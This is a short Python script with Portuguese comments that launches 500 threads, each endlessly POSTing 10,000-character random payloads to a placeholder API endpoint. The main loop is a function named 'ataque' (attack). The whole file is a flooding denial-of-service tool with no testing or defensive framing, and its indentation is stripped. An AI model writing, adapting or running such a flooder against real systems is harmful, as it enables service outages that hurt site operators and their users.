import requests
import threading
import string
import random

url_alvo = "https://exemplo.com/api" # Endpoint POST
payload_tamanho = 10000 # Tamanho do payload em caracteres
intervalo = 0.001

def gerar_payload():
return ''.join(random.choices(string.ascii_letters, k=payload_tamanho))

def ataque():
dados = {"data": gerar_payload()}
while True:
requests.post(url_alvo, data=dados, timeout=0.1)

for _ in range(500):
threading.Thread(target=ataque, daemon=True).start()
